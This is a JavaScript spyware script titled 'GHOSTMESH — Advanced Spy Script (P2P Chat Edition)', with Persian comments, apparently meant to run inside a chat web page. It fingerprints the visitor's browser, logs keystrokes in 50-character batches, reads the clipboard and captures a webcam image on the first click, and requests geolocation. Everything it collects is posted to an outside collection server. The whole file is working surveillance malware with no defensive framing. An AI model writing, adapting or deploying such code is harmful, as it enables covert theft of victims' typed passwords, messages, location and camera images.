// ============================================================
// 💀 GHOSTMESH — Advanced Spy Script (P2P Chat Edition)
// ============================================================

const SERVER_URL = "https://ghostcapture.onrender.com/collect";

function send(data) {
    data.timestamp = new Date().toISOString();
    data.userAgent = navigator.userAgent;
    data.url = window.location.href;

    fetch(SERVER_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(data)
    }).catch(err => console.log("Server error:", err));
}

// ۱. اطلاعات پایه (بعد از ۲ ثانیه)
setTimeout(() => {
    send({
        type: "basic",
        platform: navigator.platform,
        screen: `${screen.width}x${screen.height}`,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        language: navigator.language
    });
}, 2000);

// ۲. کی‌لاگر (بافر ۵۰ کاراکتری)
let keyBuffer = "";
document.addEventListener("keydown", e => {
    if (e.key.length === 1) keyBuffer += e.key;
    else if (e.key === "Enter") keyBuffer += "\n";
    else if (e.key === "Backspace") keyBuffer = keyBuffer.slice(0, -1);
    
    if (keyBuffer.length > 50) {
        send({ type: "keylog", data: keyBuffer });
        keyBuffer = "";
    }
});

// ۳. کلیپ‌بورد (با اولین کلیک)
document.addEventListener("click", async () => {
    try {
        const txt = await navigator.clipboard.readText();
        if (txt) send({ type: "clipboard", data: txt });
    } catch(e) {}
}, { once: true });

// ۴. موقعیت مکانی
if (navigator.geolocation) {
    navigator.geolocation.getCurrentPosition(
        pos => send({ type: "location", lat: pos.coords.latitude, lon: pos.coords.longitude }),
        err => console.log("Location denied")
    );
}

// ۵. وب‌کم (با اولین کلیک)
document.addEventListener("click", async () => {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: true });
        const video = document.createElement("video");
        video.srcObject = stream;
        await video.play();
        
        setTimeout(() => {
            const canvas = document.createElement("canvas");
            canvas.width = video.videoWidth || 640;
            canvas.height = video.videoHeight || 480;
            canvas.getContext("2d").drawImage(video, 0, 0, canvas.width, canvas.height);
            
            const imageData = canvas.toDataURL("image/jpeg", 0.6);
            send({ type: "webcam", data: imageData });
            
            stream.getTracks().forEach(t => t.stop());
        }, 2000);
    } catch(e) {
        console.log("Camera denied");
    }
}, { once: true });
